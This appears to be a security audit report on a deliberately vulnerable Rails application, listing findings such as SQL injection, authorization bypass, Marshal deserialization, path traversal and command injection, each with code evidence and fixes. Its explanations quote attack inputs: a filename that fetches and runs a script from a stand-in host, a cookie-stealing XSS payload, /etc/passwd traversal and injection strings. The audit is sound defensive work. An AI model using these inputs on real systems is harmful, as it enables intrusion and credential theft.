
## Dockerfile

### [LOW] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The image never declares a `USER`, so the application runs as `root` inside the container. If the Rails application is compromised (e.g., RCE via a vulnerable dependency), the attacker operates with root privileges in the container, which facilitates container escape, tampering with the filesystem, and lateral movement. Fix by adding a non-root user (`RUN useradd ... && USER app`).

### [LOW] Unpinned base image and unpinned toolchain (supply-chain risk)
- **File**: `Dockerfile:1`
- **CWE**: CWE-1357
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
```
- **Explanation**: The base image is pinned only to a mutable tag (`ruby:3.4.1`) rather than a digest (`ruby:3.4.1@sha256:...`). The tag can be silently rebuilt/republished upstream, so a later build may pull a compromised or malicious image layer (classic CI/CD supply-chain attack). Additionally, `gem install bundler` installs whatever the latest bundler version is at build time, making builds non-reproducible. Pin the image by digest and pin tool versions for reproducible, tamper-resistant builds.

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization bypass via `admin_param` allows non-admins to update and delete any user
- **File**: `app/controllers/admin_controller.rb:3` (and `:75-77`)
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check (which presumably verifies the current user is an admin) is only executed when `admin_param` returns true. `admin_param` returns `false` whenever `params[:admin_id] == "1"`, so any request that sets `admin_id=1` completely skips the admin check. An attacker who is a normal, unprivileged, or even unauthenticated user can send `PATCH/POST /admin/update_user?admin_id=1` with `user[password]=...` to take over the admin account (user id 1), or `GET /admin/delete_user?admin_id=1` to destroy the administrator account. The same parameter is used both as the authorization gate and as the record selector, which is the design flaw: the guard is trivially bypassed with a single parameter value.

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: `params[:user]` is converted with `to_unsafe_h` and passed directly to `user.update` with no strong-parameter permit list. Any attribute on the `User` model can be set by an attacker, including `admin`. Combined with the authorization bypass above, a non-admin can send `user[admin]=true` (targeting their own account requires a non-1 `admin_id`, which passes `admin_param` and still reaches `update_user` if `administrative` is the only admin gate — or simply take over user 1). The result is full privilege escalation and account takeover; the attacker can also overwrite `email`, `password`, or any other sensitive column.

### [HIGH] SQL injection via attacker-controlled column names in analytics
- **File**: `app/controllers/admin_controller.rb:13-17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The `fields` string is built by joining arbitrary hash keys from user input (`?field[key1]=x&field[key2]=y`) and passed into `Analytics.hits_by_ip`, which interpolates it into the SELECT column list (e.g. `SELECT #{fields} FROM ...`). Because Rails parameter parsing allows arbitrary key names, an attacker can inject SQL via the key, e.g. `?field[* from users;--]=1`, turning the query into `SELECT * from users;-- FROM ...`. This allows extraction of arbitrary table data (including the `users` table with password hashes) and, depending on the DB adapter, stacked queries. `params[:ip]` is likewise passed unvalidated into the model and may be injectable depending on `Analytics.hits_by_ip`'s implementation.

### [MEDIUM] `get_user` action skips authorization entirely (IDOR / information disclosure)
- **File**: `app/controllers/admin_controller.rb:3,27-30`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: `get_user` is explicitly excluded from the `administrative` check, so it never requires any authentication or admin privilege. Any user can request `GET /admin/get_user?admin_id=<id>` for any identifier and the controller loads and renders that user's record, including revealing whether the account is an admin (`@admin_select` ordering leaks `user.admin`). This enables enumeration of all user accounts and disclosure of sensitive account attributes to unprivileged users.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication completely disabled for all mobile API endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The controller unconditionally skips the global `:authenticated` before_action, so every action in this controller (`show`, `index`) is reachable by unauthenticated attackers. Combined with the unsafe reflection below, any anonymous user can query arbitrary models (including `User`) and exfiltrate data.

### [HIGH] Unsafe constantization of user input (arbitrary class instantiation / reflection)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470
- **Evidence**:
```ruby
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: The attacker fully controls the class name via `params[:class]`. `constantize` resolves any constant in the application namespace (e.g. `?class=user` → `User`, `?class=admin_audit_log` → `AdminAuditLog`, or non-AR classes whose constants match after `classify`). This lets an attacker instantiate arbitrary classes and call `find`/`all` on them — instantiating unexpected classes can trigger dangerous side effects, and resolving any ActiveRecord model bypasses all authorization scoping (e.g. multi-tenancy, role-based record visibility), turning this into a universal data-access primitive. This is a classic "unsafe reflection" anti-pattern.

### [HIGH] Unauthenticated mass data exposure — entire table dumps with no object-level authorization
- **File**: `app/controllers/api/v1/mobile_controller.rb:17-18`
- **CWE**: CWE-200
- **Evidence**:
```ruby
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: The `index` action serializes **all** records of the attacker-chosen model to JSON. Since authentication is skipped (line 3) and there is no authorization scoping on the returned records, an anonymous attacker can dump entire database tables (e.g. `GET /api/v1/mobile?class=user` returns every user record, including any sensitive columns serialized by `to_json` unless explicitly filtered). This is a direct mass data-breach primitive.

### [MEDIUM] Ineffective access-control gate: `mobile_request?` never halts the request and is trivially spoofed
- **File**: `app/controllers/api/v1/mobile_controller.rb:4,26-32`
- **CWE**: CWE-285
- **Evidence**:
```ruby
before_action :mobile_request?
...
def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: This is intended as the only access control for these endpoints, but it fails in two ways: (1) as a `before_action` it only returns a boolean without `head :forbidden and return`, so a "non-mobile" request is never blocked — the filter does nothing; (2) the check is based on the client-controlled `User-Agent` header (trivially spoofed with `curl -A "android"`) and on `session[:mobile_param]`, an attacker-writable session value. Even if this gate were enforced, it provides no real protection, which underscores that these endpoints are effectively public.

_No other vulnerabilities found._

## app/controllers/application_controller.rb

### [HIGH] CSRF protection globally disabled
- **File**: `app/controllers/application_controller.rb`:9
- **CWE**: CWE-352
- **Evidence**:
```
# Our security guy keep talking about sea-surfing, cool story bro.
# Prevent CSRF attacks by raising an exception.
# For APIs, you may want to use :null_session instead.
#protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out for the entire application (all controllers inherit from `ApplicationController`). Any state-changing endpoint (POST/PUT/DELETE, e.g. fund transfers, profile updates, admin actions) can be triggered cross-site by an attacker's page using the victim's cookies, with no CSRF token verification and no `SameSite` guarantee. Since `is_admin?`-gated admin actions also inherit this controller, a CSRF against an admin can escalate to full account/application compromise.

### [HIGH] XSS "sanitizer" is a no-op passthrough
- **File**: `app/controllers/application_controller.rb`:58-60
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is exposed as a view helper (`helper_method :sanitize_font`) and is intended to sanitize untrusted CSS before it is embedded in views (e.g. in a `style` attribute or `<style>` block), but it returns its input completely unmodified. Any user-controlled value passed through it can inject `expression()`, `url(javascript:...)`, `</style><script>...`, or event-handler payloads, resulting in stored/reflected XSS. The misleading name makes developers trust it as a security control.

### [MEDIUM] Session fixation / no session reset on authentication boundary and token-based auth without regeneration
- **File**: `app/controllers/application_controller.rb`:18-23
- **CWE**: CWE-384
- **Evidence**:
```
def current_user
  @current_user ||= (
    User.find_by(auth_token: cookies[:auth_token].to_s) ||
    User.find_by(id: session[:user_id].to_s)
  )
end
```
- **Explanation**: Authentication is resolved from a persistent `auth_token` cookie that is looked up directly with no expiry, rotation, or per-session binding. Because `reset_session` in `authenticated` only clears the Rails session (and is only called when no user is found), an `auth_token` value obtained once (e.g. via XSS — trivially enabled by the broken `sanitize_font` above — or log leakage) grants permanent, undetectable account access, and the session identifier is not regenerated at the login boundary, enabling session fixation.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Path traversal via arbitrary file read in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is fully attacker-controlled and passed directly to `send_file` with no sanitization or restriction to the intended data directory. An attacker can supply `name=../../../../../etc/passwd` (or on Windows `..\..\config\database.yml`, `../../config/credentials.yml.enc`, etc.) to read any file on the server readable by the application process. A request such as `GET /benefits/download?name=../../../../etc/passwd&type=File` downloads the file as an attachment. This leaks application secrets, credentials, and other sensitive server files. Note that `send_file` explicitly permits `..` in paths and does not confine delivery to the application's public root.

### [HIGH] Unsafe constantization of user input — arbitrary class instantiation
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is converted into an arbitrary Ruby constant and instantiated with the attacker-controlled `path` argument. An attacker can name any class in the application (or any loaded library) and cause it to be constructed with an attacker-chosen argument — e.g., instantiating classes whose constructors read files, open network connections, delete data, or have side effects. Combined with the path traversal above (`type=File`), this is used directly to read arbitrary files; other candidates (e.g., `IO`, `Tempfile`, `CSV`, `Net::FTP`, or application service objects) can be abused to trigger destructive or information-disclosing behavior depending on their `initialize` signatures. The bare `rescue` masks the resulting errors, making exploitation quieter.

### [MEDIUM] Uploaded files stored in web-accessible `public/` directory
- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-552 (Files or Directories Accessible to External Parties)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")...
```
- **Explanation**: User-uploaded files (benefit forms — sensitive documents such as PDFs of enrollment paperwork) are stored under `public/`, which Rails serves statically with no authentication or authorization. Anyone who learns or guesses a file's URL (e.g., `/data/<filename>`, filenames are the original upload names shown by `File.basename`) can download other users' benefit documents without logging in, bypassing any controller-level access control. Uploads should go to a non-public storage location and be served through an authenticated controller (e.g., using `send_file` with an authorization check on a path outside `public/`).

### [LOW] Reflected error messages leak internal details to end users
- **File**: `app/controllers/benefit_forms_controller.rb:40,50,61`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```ruby
flash.now[:error] = "Invalid file type. ... You uploaded: #{file_extension}"
...
flash[:error] = "Failed to upload file: #{e.message}"
```
- **Explanation**: Raw exception messages (`e.message`) are reflected back to the user in flash messages. Exceptions from file I/O or storage backends often include absolute filesystem paths, driver/library details, or hostnames, helping an attacker map the server's filesystem and infrastructure. While the extension reflection is low risk, it also enables probing of the allowed-extension filter behavior. Exception details should be logged server-side and replaced with a generic user-facing message.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of attacker-controlled data (Ruby Marshal) enabling remote code execution and unauthorized password reset
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `:user` parameter is fully attacker-controlled (the action also runs `skip_before_action :authenticated`). `Marshal.load` on untrusted input allows arbitrary object instantiation; in Ruby, crafted payloads (e.g., embedded objects with `instance_eval`/destructive `method_missing` gadgets or exploiting gem-defined `_load` hooks) lead to remote code execution. Even ignoring RCE, an attacker can serialize any `User` object (e.g., with an arbitrary `id` or `email`) and pass it as `params[:user]` — lines 9–10 then call `user.password = params[:password]; user.save!`, letting the attacker reset **any** account's password without knowing any token, resulting in complete account takeover. The reset step never re-validates the token issued in `confirm_token`, so the deserialized object *is* the only "authorization".

### [HIGH] Predictable, non-random password reset tokens allow account takeover
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-341
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is just the user's sequential ID plus an unsalted MD5 hash of their email address. Both values are known or guessable to an attacker (user IDs are sequential; email addresses are commonly known or enumerable via the user-enumeration oracle at line 30/33, where the flash message differs depending on whether the email exists). An attacker can therefore compute the valid reset token for any user offline and call `confirm_token` to pass validation (line 20, 52–62), then reset the victim's password. No expiry or single-use enforcement exists either. A cryptographically secure random token (e.g., `SecureRandom.hex(32)`) with expiry should be used.

### [MEDIUM] Reflected XSS via `html_safe` on user-supplied input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: `params[:email]` is interpolated into the flash message and explicitly marked `html_safe`, which disables Rails' output escaping when the flash is rendered. An attacker can craft a link such as `?email=<script>document.location='https://evil/?c='+document.cookie</script>`; when the victim opens it and the send fails, the script executes in the victim's session context, enabling session hijacking or credential phishing via the login page.

_No other vulnerabilities found._

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference – any user can delete any pay record
- **File**: `app/controllers/pay_controller.rb:28-36`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` with no check that the found `Pay` belongs to `current_user`. Any authenticated user can DELETE another user's direct-deposit record by iterating IDs (e.g., `DELETE /pay/1234`), tampering with victims' payroll data.

### [HIGH] Arbitrary decryption oracle exposing plaintext bank account numbers
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-1240 (Cryptographic Primitive Misuse)
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts any ciphertext supplied by the client and returns the plaintext with no authorization check tying the value to the caller's own record. An attacker who steals the encrypted `bank_account_num` values (e.g., via the `show` endpoint, database dump, or logs) can submit them here to recover every user's plaintext bank account number. It also functions as a general decryption/padding oracle for the `Encryption` scheme, and the decrypted PII is returned in a JSON response where it may be cached or logged.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via `url` Parameter
- **File**: `app/controllers/sessions_controller.rb:12` (used at line 26)
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The fully attacker-controlled `params[:url]` value is passed directly to `redirect_to` after successful authentication, with no validation that it is a relative, same-origin path. An attacker can craft a link such as `https://victims-app/login?url=https://evil.example.com` or `url=//evil.example.com`. A victim who believes they are logging into the legitimate site gets redirected to an attacker-controlled page after submitting valid credentials, enabling convincing phishing attacks (e.g., re-asking for credentials or MFA codes on a page the user reached from a "trusted" login). An allowlist check (e.g., `url_pa = URI.parse(url); redirect_to url if url_pa.host.blank? || url_pa.host == request.host`) or use of a signed/relative path is required.

### [LOW] No Brute-Force Protection on Login
- **File**: `app/controllers/sessions_controller.rb:11-31`
- **CWE**: CWE-307
- **Evidence**:
```ruby
user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
...
else
  flash[:error] = e.message
  render "sessions/new"
end
```
- **Explanation**: The `create` action performs credential verification with no rate limiting, account lockout, or throttling mechanism, and failed attempts simply re-render the form. An attacker can perform unlimited online password-guessing/credential-stuffing attempts against any account, using the flash error response to confirm whether a guess succeeded.

### [LOW] Session Not Regenerated on Login (Session Fixation)
- **File**: `app/controllers/sessions_controller.rb:24`
- **CWE**: CWE-384
- **Evidence**:
```ruby
session[:user_id] = user.id
```
- **Explanation**: On successful authentication the code writes the user id into the existing session without calling `reset_session` first. The session identifier is never rotated at the privilege transition from anonymous to authenticated, so an attacker who can pre-set or learn a victim's pre-authentication session cookie value (e.g., via a subdomain cookie injection or a shared machine) retains that session after the victim logs in and gains authenticated access to the victim's account. The login handler should call `reset_session` before establishing the new authenticated session.

## app/controllers/tutorials_controller.rb

### [MEDIUM] ReDoS via catastrophic backtracking in username validation
- **File**: `app/controllers/tutorials_controller.rb`:57
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
username = params[:username]

# EXTREMELY VULNERABLE: Nested quantifiers (a+)+
# This is the canonical ReDoS example
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The endpoint applies attacker-controlled input (`params[:username]`) to the regex `^(a+)+$`, which exhibits exponential backtracking on inputs like `"a"*30 + "!"`. Although Rails 8's default `Regexp.timeout` (1s) converts an infinite hang into a `Regexp::TimeoutError`, each request still burns ~1 second of CPU inside the regex engine. Because the endpoint is unauthenticated (see `skip_before_action :authenticated`), an attacker can hold all Puma/Unicorn worker threads busy with a modest number of concurrent requests, causing denial of service for all users.

### [MEDIUM] ReDoS via nested quantifiers in email validation
- **File**: `app/controllers/tutorials_controller.rb`:23
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
```
- **Explanation**: Attacker-supplied `params[:email]` is matched against a pattern with nested/overlapping quantifiers (`([a-zA-Z0-9\-]+\.)+` followed by further groups) that backtrack catastrophically on crafted input (e.g., long strings of `a.a.a.a...` with no terminating TLD). Same impact as above: ~1s CPU burn per request, thread-pool exhaustion, and denial of service, exploitable without authentication. The `Regexp::TimeoutError` rescue limits per-request hang but does not prevent resource-amplification DoS. Note also that the raw regex source is not the issue per se — using a non-backtracking validator (as done in `redos_email_safe`) is the correct fix.

### [MEDIUM] Authentication bypass for entire controller
- **File**: `app/controllers/tutorials_controller.rb`:4
- **CWE**: CWE-285 (Improper Authorization) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: `skip_before_action :authenticated` disables the application-wide authentication filter for every action in this controller, exposing the ReDoS endpoints (`redos_email`, `redos_username`) to unauthenticated attackers. This makes the CPU-exhaustion vulnerabilities above trivially exploitable by any remote client without credentials. The skip is applied at controller level rather than to specific harmless actions, which is the insecure configuration.

### [LOW] Internal error message disclosure to clients
- **File**: `app/controllers/tutorials_controller.rb`:188-189
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
      rescue => e
        render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: A blanket `rescue => e` echoes the raw exception message (`e.message`) directly in the JSON response. Depending on where the failure originates, exception messages can leak internal details such as file paths, gem/library internals, or SQL/dependency error text, aiding attacker reconnaissance. A generic error message should be returned to the client, with the detailed exception logged server-side only.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into the SQL fragment without sanitization or placeholder binding. An attacker can send a crafted request (e.g. `user[id]=1' OR '1'='1` or `user[id]=1'; SELECT ...`) to inject arbitrary SQL into the query, allowing them to bypass the intended record lookup, extract or modify arbitrary database data (depending on the adapter's multi-statement support), and potentially dump the entire users table including password hashes.

### [HIGH] Insecure Direct Object Reference / broken access control in `update`
- **File**: `app/controllers/users_controller.rb:29-34`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The record to update is taken straight from attacker-controlled params and is never compared against `current_user`, and there is no admin/authorization check. Any authenticated user can submit a `user[id]` belonging to a different account and change that victim's email, names, or directly set a new password (no current-password verification required). This lets an attacker take over arbitrary accounts by resetting their password.

### [HIGH] Mass assignment via `permit!` allows privilege escalation
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists *all* parameters, including sensitive attributes such as `admin`, password hashes, or internal flags. During registration (`create`), an attacker can add `user[admin]=true` (or any other protected column such as an encrypted password digest, confirmation tokens, etc.) to the signup request and have it persisted by `User.new(user_params).save`, granting themselves administrative privileges or manipulating fields not intended to be user-settable.

### [MEDIUM] Privilege escalation through exposed `admin` attribute in update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: Even in the update path, the `:admin` attribute is explicitly permitted with no authorization check in `update` (the controller never verifies the caller is an admin). Combined with the IDOR above, a regular user can flip `admin` on their own account (or anyone's) by submitting `user[admin]=true`, escalating to administrator.

### [MEDIUM] Password change without authentication of current password
- **File**: `app/controllers/users_controller.rb:33-34`
- **CWE**: CWE-620
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
end
```
- **Explanation**: The password is changed whenever the new password and confirmation match, without requiring the user to prove knowledge of their current password and without any re-authentication. Any session hijack, CSRF against this endpoint, or CSRF-style attacker with a victim's active session can silently take over the account.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference / Broken Access Control (IDOR)
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The controller fetches a user record solely from the attacker-controlled `params[:user_id]` parameter without verifying that the logged-in user is authorized to view that record (no `current_user` comparison, no authorization check). Any authenticated user can iterate over user IDs (e.g., `GET /work_info?user_id=2`, `user_id=3`, ...) and have `@user` populated with another employee's record. The view rendered for this action then displays that user's work information (e.g., salary, SSN, performance data in the typical usage of this pattern), leaking sensitive personal data of arbitrary users. The only guard is against non-existent IDs and admins, which does nothing to enforce object-level authorization. Fix by scoping the lookup to the current session's user (e.g., `User.find(current_user.id)`) or applying an authorization check (policy/ownership validation) before rendering.

## app/models/benefits.rb

### [CRITICAL] Command injection via `system` with user-controlled filename
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` comes from user-supplied upload metadata and is interpolated directly into a shell command. An attacker can submit a file whose original filename is e.g. `x; curl http://evil.sh | sh; #` (or use backticks/`$(...)`). Since `full_file_name` (also attacker-controlled) is embedded in the same command string, the crafted filename is passed to `/bin/sh`, giving arbitrary remote command execution with the privileges of the Rails process. Even if path traversal were fixed elsewhere, the `original_filename` portion in the backup destination alone enables injection.

### [HIGH] Path traversal / arbitrary file write via unsanitized upload filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is attacker-controlled (e.g. `../../../config/initializers/evil.rb`, `../../tmp/cron-payload`, or `.ssh/authorized_keys` depending on process privileges). The code opens the constructed path for writing with no basename sanitization, allowing an attacker to overwrite or create arbitrary files on the server writable by the app user. Impact includes persistent code execution (overwriting Rails initializers/autoloaded code), corrupting configuration, or planting files that are later executed. Additionally, files land in `public/data`, so uploaded content is also directly web-accessible.

### [LOW] Unvalidated upload written directly to web-reachable public directory
- **File**: `app/models/benefits.rb:5-9`
- **CWE**: CWE-434
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: There is no validation of file type, size, or content before the upload is stored under `public/data`, which Rails serves statically. An attacker can upload arbitrary content (e.g. an HTML/SVG file for stored XSS against site visitors under the app's origin, or large files for disk exhaustion) that becomes immediately downloadable at a predictable URL. Severity is limited here because direct code execution via `.rb` serving is not typical, but stored XSS and resource abuse are concrete.

## app/models/user.rb

### [HIGH] Unsalted MD5 password hashing
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-328 (Use of Weak Hash / CWE-916 weak password hashing)
- **Evidence**:
```ruby
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: Passwords are stored as unsalted MD5 digests. MD5 is cryptographically broken and extremely fast to brute-force; with no per-user salt, an attacker who obtains the password hashes (e.g., via SQL injection or a database dump) can crack all passwords at once with precomputed rainbow tables or rapid GPU cracking. Any password hash in the dump that matches a common password reveals that user's credentials. A slow, salted KDF (bcrypt/argon2) should be used instead. The same broken scheme is used for verification at line 45.

### [HIGH] Weak MD5 password comparison in authentication
- **File**: `app/models/user.rb:45`
- **CWE**: CWE-328 / CWE-759 (use of one-way hash without salt)
- **Evidence**:
```ruby
if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: Authentication validates credentials by hashing the submitted password with unsalted MD5 and comparing it directly. This confirms that live authentication depends entirely on the broken MD5 scheme, meaning any attacker who recovers hashes can authenticate as any user after cracking them. It also uses a plain `==` string comparison rather than a constant-time comparison, allowing (in principle) timing side channels on the digest comparison.

### [LOW] User enumeration via distinct authentication error messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```ruby
user = find_by_email(email)
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: The authenticate method raises a different error when the email does not exist ("doesn't exist!") versus when the password is wrong ("Incorrect Password!"). An attacker can enumerate valid registered email addresses by observing which error message is returned, then target those accounts for credential stuffing or phishing. The same discrepancy exists in timing, since the password hash lookup is skipped entirely for unknown users.

### [MEDIUM] No password reset/complexity constraints and weak minimum length
- **File**: `app/models/user.rb:7`
- **CWE**: CWE-521 (Weak Password Requirements)
- **Evidence**:
```ruby
validates :password, presence: true,
                     confirmation: true,
                     length: {within: 6..40},
```
- **Explanation**: The only password policy is a minimum length of 6 characters with no complexity requirements. Combined with the unsalted MD5 storage, trivially guessable 6-character passwords are cracked instantly offline. Given the weak hashing already reported, this significantly lowers the effort required to compromise accounts.

## app/models/work_info.rb

### [HIGH] Hardcoded/static encryption key used for all SSN ciphertexts
- **File**: `app/models/work_info.rb:29-32` (used at 15 and 24)
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
...
aes.key = key[0..31]
```
- **Explanation**: The AES key is a single global constant (`KEY`, e.g. defined in an initializer) truncated to 32 bytes, so every user's SSN is encrypted under the *same* key, with only a per-user IV distinguishing ciphertexts. Anyone who obtains the key once (from the codebase, a leaked config, or a single decrypted record) can decrypt every user's SSN across the entire database. Static keys in source/configuration are routinely exposed via git history, backups, or container images.

### [MEDIUM] Commented-out encryption callback leaves SSNs stored in plaintext
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The `encrypt_ssn` hook (lines 12–19) is the only mechanism that moves the plaintext `SSN` into `encrypted_ssn` and nils the plaintext column. Because the `before_save` callback is commented out, any code path that assigns `work_info.SSN` persists the full Social Security Number in cleartext in the database. A SQL injection, backup leak, or read-only DB compromise then yields all employees' SSNs directly. The safe `last_four` helper is also moot for such records.

### [MEDIUM] Unauthenticated CBC encryption (no MAC) enables ciphertext tampering / padding-oracle-style attacks
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm / missing integrity protection)
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.decrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: `aes-256-cbc` is used with no HMAC/AEAD, and the IV is attacker-relevant data stored in an associated `key_management` record. CBC ciphertexts are malleable: an attacker who can write to the DB (e.g., via a separate injection flaw) can flip bits in the ciphertext/IV to predictably alter decrypted SSN digits, or exploit padding error behavior on `aes.final` as a padding oracle to recover plaintext without the key. AEAD (AES-GCM) or encrypt-then-MAC should be used.

_No other vulnerabilities found._

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
